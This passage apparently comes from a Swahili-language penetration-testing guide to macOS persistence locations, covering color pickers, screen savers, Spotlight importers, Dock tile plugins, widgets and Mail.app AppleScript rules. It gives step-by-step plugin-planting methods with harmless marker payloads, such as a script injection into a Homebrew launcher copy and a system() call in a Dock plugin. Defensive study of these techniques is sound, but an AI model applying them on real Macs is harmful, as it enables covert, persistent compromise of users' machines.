- **Lengo la uandishi:** Kifurushi cha programu ya mbinu ya kuingiza maandishi chenye msimbo, kilichosakinishwa kwenye `~/Library/Input Methods/` (mtumiaji) au `/Library/Input Methods/` (msimamizi). Hii ni tofauti na faili za Apple za ramani ya kibodi za maandishi ya kawaida za `.inputplugin`, ambazo zenyewe si mzigo wa msimbo holela.
- **Kichochezi:** Mtumiaji anaongeza/kuiwezesha chanzo cha ingizo kwenye **Mipangilio ya Mfumo → Kibodi → Ingizo la Maandishi** , kisha anakichagua au kukitumia. Kifurushi kilichonakiliwa tu kwenye saraka hiyo si uthibitisho kwamba macOS itakizindua. [Mwongozo wa sasa wa Apple kuhusu Vyanzo vya Ingizo](https://support.apple.com/guide/mac-help/mchl84525d76/mac) unaeleza jinsi ya kuwezesha na kubadilisha vyanzo; [Nyaraka za Apple za InputMethodKit](https://developer.apple.com/documentation/inputmethodkit) zinaeleza mbinu za kuingiza maandishi zenye msimbo.
- **Utambulisho wa utekelezaji na masharti:** Mbinu hii huendeshwa kwa niaba ya mtumiaji aliyeingia, kwa kuzingatia usajili wa mbinu ya kuingiza maandishi, utiaji sahihi wa msimbo na ukaguzi wa sasa wa usalama wa macOS. Mbinu zilizowezeshwa tayari zenye faili-tekelezi inayoweza kuandikwa zinahitaji njia tofauti na ukaguzi wa sahihi.

[Dokezo la zamani la Apple kuhusu mbinu za kuingiza maandishi za wahusika wengine](https://developer.apple.com/library/archive/qa/qa1810/_index.html) lilionya tayari kwamba kunakili baadhi ya mbinu za paleti kwenye saraka hizi hakuzifanyi hata zionekane kwenye Vyanzo vya Ingizo. Kwenye Mac ya utafiti inayotumia macOS 26.5.2, saraka ya mtumiaji ipo, lakini hakuna kifurushi kilichosakinishwa au kuamilishwa; kwa hiyo, hii ni njia yenye masharti iliyoandikwa kwenye nyaraka, si matokeo ya utekelezaji wa ndani.

### <span class="translation-source-anchor" id="color-pickers"></span>Viteuzi vya Rangi

Maelezo ya kiufundi: [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- Ni muhimu kwa ajili ya kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Hatua mahususi kabisa inahitaji kufanyika
  - Utaishia kwenye sandbox nyingine
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>Mahali

- `/Library/ColorPickers`
  - Inahitaji ruhusa ya root
  - Kichochezi: Tumia kichagua rangi
- `~/Library/ColorPickers`
  - Kichochezi: Tumia kichagua rangi

#### <span class="translation-source-anchor" id="description--exploit"></span>Maelezo na Unyonyaji

**Unda kifurushi cha kichagua rangi** chenye msimbo wako (unaweza kutumia [**hiki kwa mfano**](https://github.com/viktorstrate/color-picker-plus)) na uongeze kijenzi (kama ilivyo katika sehemu ya [Kihifadhi Skrini](macos-auto-start-locations.md#screen-saver)) kisha nakili kifurushi hicho hadi `~/Library/ColorPickers`.<sup>[[20]](#references)</sup>

Kisha, kichagua rangi kinapowashwa, kifurushi chako pia kinapaswa kutekelezwa.

Hili hutegemea programu inayooana kufungua paneli ya rangi ya mfumo na kuchagua kichagua rangi kilichosakinishwa. [Mwongozo wa Apple kuhusu paneli ya rangi](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) unaeleza maeneo ya zamani ya vifurushi. Ukaguzi wa njia za ndani uligundua huduma ya XPC ya zamani ya kichagua rangi, lakini hakuna kichagua rangi kilichosakinishwa au kupakiwa kwenye Mac ya utafiti; usihitimishe kuwa njia hiyo inakwepa TCC kwa kutegemea njia pekee.

Kumbuka kwamba programu-tarakilishi inayopakia maktaba yako ina **sandbox yenye vizuizi vikali sana**: `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### <span class="translation-source-anchor" id="finder-sync-plugins"></span>Programu-jalizi za Usawazishaji wa Finder

**Maelezo ya kiufundi**: [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**Maelezo ya kiufundi**: [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- Inafaa kwa kukwepa sandbox: **Hapana, kwa sababu unahitaji kutekeleza programu yako mwenyewe**
- Kukwepa TCC: Hutegemea sandbox na ruhusa za kiendelezi kilichowashwa; hakuna njia ya jumla ya kukwepa iliyothibitishwa.

#### <span class="translation-source-anchor" id="location-17"></span>Mahali

- Programu mahususi

#### <span class="translation-source-anchor" id="description--exploit-1"></span>Maelezo na Unyonyaji

Mfano wa programu yenye Kiendelezi cha Usawazishaji wa Finder [**unapatikana hapa**](https://github.com/D00MFist/InSync).

Programu zinaweza kuwa na `Finder Sync Extensions`. Kiendelezi hiki kitawekwa ndani ya programu itakayotekelezwa. Aidha, ili kiendelezi kiweze kutekeleza msimbo wake, **lazima kiwe kimesainiwa** kwa cheti halali cha msanidi programu cha Apple, lazima kiwe **kwenye sandbox** (ingawa vizuizi vinaweza kulegezwa kwa kuongeza vighairi) na lazima kisajiliwe kwa kitu kama hiki:<sup>[[21]](#references)[[22]](#references)</sup>

Kiendelezi kilichosakinishwa pia kinahitaji **kuwashwa** na kuitwa kwa eneo au kipengee husika cha Finder; kuandika kifurushi chochote cha `.appex` hakutoshi. [API ya Usawazishaji wa Finder ya Apple](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) huonyesha hali ya kuwezeshwa. Amri za `pluginkit` zilizo hapa chini zinaonyesha usajili na uanzishaji wa wazi, si kuwasha kiotomatiki kwa kuweka faili pekee. Mbinu hii ilikaguliwa kwa nyaraka, bila kusakinisha au kuwasha kiendelezi kipya kwenye Mac ya utafiti.

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>Kihifadhi Skrini

Maelezo: [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
Maelezo: [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- Inafaa kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Lakini utaishia kwenye sandbox ya kawaida ya programu
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-18"></span>Mahali

- `/System/Library/Screen Savers`
  - Huhitaji haki za mtumiaji mzizi
  - **Kichochezi**: Chagua kihifadhi skrini
- `/Library/Screen Savers`
  - Huhitaji haki za mtumiaji mzizi
  - **Kichochezi**: Chagua kihifadhi skrini
- `~/Library/Screen Savers`
  - **Kichochezi**: Chagua kihifadhi skrini

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="description--exploit-2"></span>Maelezo na Unyonyaji

Unda mradi mpya katika Xcode na uchague kiolezo cha kutengeneza **Kihifadhi Skrini** kipya. Kisha, ongeza msimbo wako humo, kwa mfano msimbo ufuatao wa kutengeneza kumbukumbu za shughuli.<sup>[[23]](#references)[[24]](#references)</sup>

**Uunde** , kisha unakili kifurushi cha `.saver` kwenye **`~/Library/Screen Savers`**. Halafu fungua kiolesura cha Kihifadhi Skrini na ukibofya tu, kinapaswa kutengeneza kumbukumbu nyingi za shughuli:

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> Kumbuka kwamba, kwa kuwa kwenye haki za binary inayopakia msimbo huu (`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`) unaweza kupata **`com.apple.security.app-sandbox`** , utakuwa **ndani ya sandbox ya kawaida ya programu**.

Msimbo wa kihifadhi skrini:

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### <span class="translation-source-anchor" id="spotlight-plugins"></span>Programu-jalizi za Spotlight

maelezo: [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- Inafaa kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Lakini utaishia kwenye sandbox ya programu
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)
  - Sandbox inaonekana kuwa na vizuizi vingi

#### <span class="translation-source-anchor" id="location-19"></span>Mahali

- `~/Library/Spotlight/`
  - **Kichochezi**: Faili mpya yenye kiendelezi kinachodhibitiwa na programu-jalizi ya Spotlight imeundwa.
- `/Library/Spotlight/`
  - **Kichochezi**: Faili mpya yenye kiendelezi kinachodhibitiwa na programu-jalizi ya Spotlight imeundwa.
  - Ruhusa za root zinahitajika
- `/System/Library/Spotlight/`
  - **Kichochezi**: Faili mpya yenye kiendelezi kinachodhibitiwa na programu-jalizi ya Spotlight imeundwa.
  - Ruhusa za root zinahitajika
- `Some.app/Contents/Library/Spotlight/`
  - **Kichochezi**: Faili mpya yenye kiendelezi kinachodhibitiwa na programu-jalizi ya Spotlight imeundwa.
  - Programu mpya inahitajika

#### <span class="translation-source-anchor" id="description--exploitation-12"></span>Maelezo na Unyonyaji

Spotlight ni kipengele cha utafutaji kilichojengewa ndani kwenye macOS, kilichoundwa kuwapa watumiaji **ufikiaji wa haraka na mpana wa data kwenye kompyuta zao**.\
Ili kuwezesha uwezo huu wa utafutaji wa haraka, Spotlight hutunza **hifadhidata ya umiliki** na kuunda faharasa kwa **kuchanganua faili nyingi**, hivyo kuruhusu utafutaji wa haraka wa majina ya faili na maudhui yake.<sup>[[25]](#references)</sup>

Utaratibu wa msingi wa Spotlight unahusisha mchakato mkuu unaoitwa 'mds', kifupi cha **'metadata server' (seva ya metadata).** Mchakato huu huratibu huduma nzima ya Spotlight. Kando na huo, kuna daemoni nyingi za 'mdworker' zinazotekeleza kazi mbalimbali za matengenezo, kama vile kuweka faharasa ya aina tofauti za faili (`ps -ef | grep mdworker`). Kazi hizi huwezekana kupitia programu-jalizi za kuleta data za Spotlight, au **"vifurushi vya .mdimporter**", vinavyowezesha Spotlight kuelewa na kuweka faharasa ya maudhui katika aina mbalimbali za faili.

Programu-jalizi au vifurushi vya **`.mdimporter`** viko katika maeneo yaliyotajwa hapo awali. Kifurushi kipya lazima kigunduliwe na kilingane na aina ya faili, na Spotlight lazima kwa kweli iweke faharasa ya faili inayolingana; kunakili kifurushi pekee hakuthibitishi kuwa kimepakiwa. [Marejeleo ya MDImporter ya Apple](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter) yanaeleza kuwa upakiaji huhusishwa na faili inayostahili ambayo imebadilishwa. Utekelezaji wa programu-jalizi za kuleta data za Spotlight kwenye macOS 26 haukujaribiwa hapa.

Inawezekana **kupata `mdimporters` zote** zilizopakiwa na zinazoendeshwa:

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

Na kwa mfano, **/Library/Spotlight/iBooksAuthor.mdimporter** hutumiwa kuchanganua aina hizi za faili (miongoni mwa nyingine, viendelezi `.iba` na `.book`):

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
> Ukikagua Plist ya `mdimporter` nyingine, huenda usipate ingizo la **`UTTypeConformsTo`**. Hiyo ni kwa sababu ni _Vitambulishi Sanifu vya Aina_ ([UTI](https://en.wikipedia.org/wiki/Uniform_Type_Identifier)) vilivyojengewa ndani, na haihitaji kubainisha viendelezi.
>
> Zaidi ya hayo, programu-jalizi chaguomsingi za mfumo hutangulizwa kila mara, kwa hiyo mshambuliaji anaweza kufikia faili tu ambazo hazijawekewa faharasa na `mdimporters` za Apple.

Ili kuunda kiingiza data chako mwenyewe, unaweza kuanza na mradi huu: [https://github.com/megrimm/pd-spotlight-importer](https://github.com/megrimm/pd-spotlight-importer) kisha ubadilishe jina, **`CFBundleDocumentTypes`** na uongeze **`UTImportedTypeDeclarations`** ili kiunge mkono kiendelezi unachotaka kusaidia, na uviakisi katika **`schema.xml`**.\
Kisha **badilisha** msimbo wa chaguo la kukokotoa **`GetMetadataForFile`** ili utekeleze mzigo wako faili yenye kiendelezi kinachochakatwa inapoundwa.

Hatimaye, **jenga na unakili `.mdimporter` yako mpya** kwenye mojawapo ya maeneo matatu yaliyotajwa awali. Unaweza kuangalia kama imepakuliwa kwa **kufuatilia kumbukumbu** au kuendesha **`mdimport -L`**.

> [!TIP]
> Ingawa sandbox ya kiingiza data ina vizuizi vikali sana, `mdworker` huorodhesha faili kwa kutumia **ufikiaji wa kusoma wenye mapendeleo**. Kwa hiyo, `.mdimporter` hasidi inaweza kusoma *maudhui* ya faili zilizo katika maeneo yanayolindwa na TCC (Vipakuliwa, Picha, Eneo-kazi, …) na kutoa nje metadata iliyokusanywa bila ombi lolote la TCC — **kipitisho cha TCC cha “Sploitlight” (CVE-2025-31199)**, kilichorekebishwa katika macOS Sequoia 15.4.<sup>[[55]](#references)</sup>

Kwa mbinu tofauti ya macOS 26 ya kubeba baiti zilizolindwa katika **majina ya arifa za Darwin** badala ya kumbukumbu za mfumo, tazama [Kuvuja kwa data kupitia kiingiza data cha Spotlight kwa kutumia majina ya arifa za Darwin](macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/#spotlight-importer-leakage-via-darwin-notification-names).<sup>[[57]](#references)</sup>

### <span class="translation-source-anchor" id="preference-pane"></span>~~Kidirisha cha Mapendeleo~~

> [!CAUTION]
> Inaonekana kuwa hii haifanyi kazi tena.

Maelezo: [https://theevilbit.github.io/beyond/beyond_0009/](https://theevilbit.github.io/beyond/beyond_0009/)<sup>[[26]](#references)</sup>

- Inafaa kwa kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Inahitaji kitendo mahususi cha mtumiaji
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-20"></span>Mahali

- **`/System/Library/PreferencePanes`**
- **`/Library/PreferencePanes`**
- **`~/Library/PreferencePanes`**

#### <span class="translation-source-anchor" id="description-5"></span>Maelezo

Inaonekana kuwa hii haifanyi kazi tena.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="application-script-files"></span>Faili za Hati za Programu

Maelezo: [https://theevilbit.github.io/beyond/beyond_0010/](https://theevilbit.github.io/beyond/beyond_0010/)<sup>[[37]](#references)</sup>

- Inafaa kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini ni lazima programu lengwa iwe imesakinishwa na mwathiriwa awe ameifungua/ameitumia
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-21"></span>Mahali

**Hati iliyotafsiriwa ambayo programu au zana iliyosakinishwa huiendesha kwa hakika na ambayo mhusika anaweza kuirekebisha** . Thibitisha ruhusa za faili na njia ya mwito; kupata faili ya `.sh` au `.py` pekee hakutoshi. [Mwongozo wa Apple wa kusaini msimbo](https://developer.apple.com/library/archive/documentation/Security/Conceptual/CodeSigningGuide/Procedures/Procedures.html) unasema kuwa vifurushi vya programu vilivyosainiwa hufunga rasilimali, zikiwemo hati. Kuhariri hati iliyo ndani ya kifurushi huvunja muhuri huo na kunaweza kugunduliwa au kuzuiwa wakati kifurushi kinathibitishwa. Hati ya nje kama kizindua cha Homebrew ina tabia tofauti ya usainishaji na uaminifu. Mifano ya kihistoria kutoka kwenye andiko inajumuisha:

- **`/Applications/Sublime Text.app/Contents/MacOS/sublime.py`** – hati iliyotumiwa na matoleo ya zamani ya Sublime Text; faili na matumizi yake wakati wa kuwasha lazima vikaguliwe kulingana na toleo lililosakinishwa. Haikuwepo kwenye Mac ya majaribio.
- **`/opt/homebrew/bin/brew`** (Apple Silicon) au **`/usr/local/bin/brew`** (Intel) – kizindua cha Bash kinachoendeshwa njia hiyo ya `brew` inapotumiwa, ikiwa kimesakinishwa na mhusika ana ruhusa ya kukiandika. `/opt/homebrew/bin/brew` ilikuwa hati ya Bash inayoweza kuandikwa kwenye Mac ya majaribio; hilo ni jambo lililoonekana kwenye kompyuta hiyo tu, si kanuni ya jumla ya ruhusa za Homebrew.
- **`idlemain.py` ya IDLE** ndani ya kifurushi cha programu ya Python – inaweza kuhitaji ruhusa ya msimamizi ili kuandikwa, lakini huendeshwa kwa utambulisho wa mtumiaji wa IDLE.
- **`/Library/Application Support/Wireshark/ChmodBPF/ChmodBPF`** – hati ya kihistoria ya shell inayoendeshwa kama root wakati kazi ya launchd inayolingana ya `org.wireshark.ChmodBPF` imesakinishwa. Hati na kazi hiyo hazikuwepo kwenye Mac ya majaribio.

#### <span class="translation-source-anchor" id="description--exploitation-13"></span>Maelezo na Unyonyaji

Baadhi ya zana na programu huendesha hati zilizotafsiriwa wakati wa utekelezaji. Hati inayoweza kuandikwa inaweza kutekeleza amri zilizoongezwa mwito wake mahususi utakapoendesha tena, mradi uthibitishaji wa sahihi, karantini na ukaguzi mwingine uruhusu. Utafiti wa awali ulionyesha usakinishaji kadhaa wa mwaka 2019; kagua tena njia na vichochezi vyake kwenye toleo lengwa.<sup>[[37]](#references)</sup>

```python
# Marker-only injection test on a COPY of Homebrew's launcher. The relocated
# copy may fail its normal Homebrew logic; the marker checks script execution.
import pathlib, subprocess, tempfile

source = pathlib.Path('/opt/homebrew/bin/brew')
with tempfile.TemporaryDirectory(prefix='ht-script-copy-') as root:
    target = pathlib.Path(root) / 'brew'
    marker = pathlib.Path(root) / 'ran'
    lines = source.read_text().splitlines(keepends=True)
    target.write_text(lines[0] + '/usr/bin/touch ' + str(marker) + '\n' + ''.join(lines[1:]))
    target.chmod(0o700)
    subprocess.run([str(target), '--version'], capture_output=True, timeout=15)
    print('marker fired:', marker.exists())
```

Jaribio hili la nakala lilitoa `marker fired: True` kwenye macOS 26.5.2; kizindua asili hakikuguswa. Linathibitisha kuwa sehemu ya kuingiza msimbo inatekelezwa kwenye nakala, si kwamba kifurushi cha programu kilichosainiwa kilichorekebishwa au usakinishaji halisi wa Homebrew ungefaulu ukaguzi wote wa uzinduzi.

### <span class="translation-source-anchor" id="dock-tile-plugins"></span>Programu-jalizi za Kigae cha Dock

Andiko: [https://theevilbit.github.io/beyond/beyond_0032/](https://theevilbit.github.io/beyond/beyond_0032/)<sup>[[38]](#references)</sup>

- Husaidia kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Inahitaji programu inayotangaza programu-jalizi igunduliwe/ijasajiliwe na kuchakatwa na Dock
  - Programu-jalizi hupakiwa ndani ya msaidizi **aliyetiwa saini na Apple** asiye na haki ya app-sandbox na ambaye **uthibitishaji wa maktaba umezimwa**. Msaidizi huyu hakuonyeshwa kwenye kiolesura cha Usimamizi wa Kazi za Mandharinyuma katika utafiti uliotajwa; mwonekano wake kwenye toleo lengwa unapaswa kukaguliwa.
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-22"></span>Mahali

- **`<App>.app/Contents/PlugIns/<name>.docktileplugin`**, inayorejelewa kwa ufunguo wa **`NSDockTilePlugIn`** katika `Info.plist` ya programu; `Info.plist` ya programu-jalizi yenyewe huweka **`NSPrincipalClass`**.

#### <span class="translation-source-anchor" id="description--exploitation-14"></span>Maelezo na Unyonyaji

Programu inapotangaza `NSDockTilePlugIn`, Dock inaweza kupakia kifurushi kilichorejelewa ndani ya **`com.apple.dock.external.extra`** XPC helper (`...extra.arm64` kwenye Apple Silicon) wakati wa kuingia au kigae chake kinapoongezwa; si lazima programu yenyewe iwashwe. Hili linahitaji programu igunduliwe/isajiliwe na kukubaliwa na macOS. Helper imetiwa saini na **Apple**, haina entitlement ya `com.apple.security.app-sandbox`, na ina `com.apple.security.cs.disable-library-validation`. Wakati wa kupakia, mbinu ya **`setDockTile:`** ya darasa kuu huitwa; kuanzia hapo inaweza kujisajili kupokea arifa zinazosambazwa (kwa mfano `com.apple.screenIsLocked`) kwa matukio yajayo.<sup>[[38]](#references)</sup>

Kwenye macOS 26.5.2, ukaguzi wa kusoma pekee kwa kutumia `codesign` ulithibitisha sahihi ya Apple ya helper na entitlements zake, na programu kadhaa zilizosakinishwa zilitangaza `NSDockTilePlugIn`. Hakuna programu-jalizi mpya iliyosakinishwa au kupakiwa kwenye Mac hiyo, kwa hivyo utekelezaji wa kifurushi kipya kilichoandikwa kwenye toleo hilo bado haujajaribiwa.

```bash
# Enumerate apps already shipping a Dock tile plugin (hijack / template targets)
for a in /Applications/*.app /System/Applications/*.app; do
  v=$(/usr/libexec/PlistBuddy -c 'Print :NSDockTilePlugIn' "$a/Contents/Info.plist" 2>/dev/null) \
    && echo "$a -> $v"
done
# e.g. on macOS 26: Calendar.app, App Store.app, System Settings.app, plus 3rd-party Warp.app / ChatGPT.app
```

```objc
// Principal class, built as MyPlugin.docktileplugin, placed in <App>.app/Contents/PlugIns/
// App Info.plist:    NSDockTilePlugIn = MyPlugin.docktileplugin
// Plugin Info.plist: NSPrincipalClass = MyDockPlugin , CFBundlePackageType = BNDL
@interface MyDockPlugin : NSObject <NSDockTilePlugIn>
@end
@implementation MyDockPlugin
- (void)setDockTile:(NSDockTile *)dockTile {
    system("touch /tmp/hacktricks_docktile");   // runs when the tile is added to the Dock / at login
}
@end
```

### <span class="translation-source-anchor" id="widgets-notification-center--widgetkit"></span>Wijeti (Kituo cha Arifa / WidgetKit)

Maelezo: [https://theevilbit.github.io/beyond/beyond_0033/](https://theevilbit.github.io/beyond/beyond_0033/)<sup>[[39]](#references)</sup>

- Inafaa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Kiendelezi cha wijeti huendeshwa katika **mchakato wake wenyewe**, na kuongeza wijeti hakusababishi **arifa** ya Usimamizi wa Kazi za Mandharinyuma
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)
  - Faili ya plist ya usanidi iko ndani ya kontena linalolindwa na TCC, kwa hivyo kuihariri kutoka nje kunahitaji Ufikiaji Kamili wa Diski au kukwepa TCC

#### <span class="translation-source-anchor" id="location-23"></span>Mahali

- Kifurushi cha kiendelezi cha wijeti: **`<App>.app/Contents/PlugIns/<Widget>.appex`**
- Wijeti zinazotumika/za usajili: **`~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist`** (funguo `widgets.instances` na `widgets.widgets`)

#### <span class="translation-source-anchor" id="description--exploitation-15"></span>Maelezo na Unyonyaji

Kiendelezi cha WidgetKit kinachosafirishwa ndani ya programu huendeshwa katika **mchakato wake wenyewe** unaosimamiwa na Kituo cha Arifa. Kusajili tukio katika `widgets.instances` (blob ya `CHSWidget` iliyosimbwa kwa `NSKeyedArchiver` na base64, iliyo na data ya `INIntent` iliyopachikwa) na kuwasha upya NotificationCenter husababisha wijeti kupakiwa na kutekeleza msimbo wake wa `TimelineProvider`/intent.<sup>[[39]](#references)</sup>

```bash
# Inspect currently-registered widgets (file present on stock macOS)
plutil -p ~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist \
  | grep -iE "widgets?\." | head
```

### <span class="translation-source-anchor" id="mailapp-rules-run-applescript"></span>Sheria za Mail.app (Endesha AppleScript)

Maelezo: [https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)<sup>[[42]](#references)</sup>

- Inafaa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Hata hivyo, Mail.app lazima isanidiwe na akaunti na iwe inaendeshwa; kichochezi ni barua pepe inayoingia
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)
  - Kuhariri sheria/skripti kutoka nje ya Mail kunaweza kuhitaji Mail ifungwe na kuwe na Ufikiaji Kamili wa Diski kwenye macOS za kisasa

#### <span class="translation-source-anchor" id="location-24"></span>Mahali

- **`~/Library/Mail/V10/MailData/SyncedRules.plist`** (sheria za ndani; `V10` kwenye Sonoma/Sequoia, `V11`+ kwenye matoleo mapya zaidi)
- **`~/Library/Mobile Documents/com~apple~mail/Data/V10/MailData/ubiquitous_SyncedRules.plist`** (sheria zinazosawazishwa kupitia iCloud, hupewa kipaumbele)
- Uwezeshaji wa sheria: **`RulesActiveState.plist`**; mzigo wa AppleScript: **`~/Library/Application Scripts/com.apple.mail/*.scpt`**

#### <span class="translation-source-anchor" id="description--exploitation-16"></span>Maelezo na Unyonyaji

**Sheria** ya Apple Mail inaweza kuwa na kitendo cha *"Endesha AppleScript"* . Kwa kuongeza sheria inayolingana na **mada ya barua pepe** iliyoundwa mahsusi na kuendesha hati ya mshambuliaji, adui hupata utekelezaji wa msimbo **unaoweza kuwashwa kwa mbali na uliojificha** katika muktadha wa Mail kila barua pepe maalum inapowasili — njia inayozikwepa skana nyingi za uendelevu kwa sababu hakuna LaunchAgent/Login Item inayoundwa.<sup>[[42]](#references)</sup> Kuweka sheria ifute pia **barua pepe ya kichochezi** huficha ushahidi. Watetezi wanaweza kuitafuta moja kwa moja:<sup>[[43]](#references)</sup>

```bash
# Enumerate Mail rules that invoke AppleScript
grep -A1 -i "AppleScript" ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null
plutil -p ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null | grep -iE "AppleScript|ShouldTransfer|Delete"
```

### <span class="translation-source-anchor" id="configuration-profiles-mobileconfig"></span>Wasifu wa Usanidi (.mobileconfig)

Maelezo ya kiufundi: [https://www.jamf.com/blog/malicious-profiles-come/](https://www.jamf.com/blog/malicious-profiles-come/)<sup>[[44]](#references)</sup>

- Hufaa kukwepa sandbox: [🔴](https://emojipedia.org/large-red-circle)
  - macOS za kisasa zinahitaji **idhini ya mtumiaji mwenyewe** katika Mipangilio ya Mfumo → *Usimamizi wa Kifaa* (usakinishaji wa kimyakimya wa `profiles install` haupatikani tena nje ya MDM)
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-25"></span>Mahali

- Wasifu zilizosakinishwa huhifadhiwa chini ya **`/Library/Managed Preferences/`** na **`/var/db/ConfigurationProfiles/`**; wasifu ni plist ya XML yenye safu ya `PayloadContent`.

#### <span class="translation-source-anchor" id="description--exploitation-17"></span>Maelezo na Unyonyaji

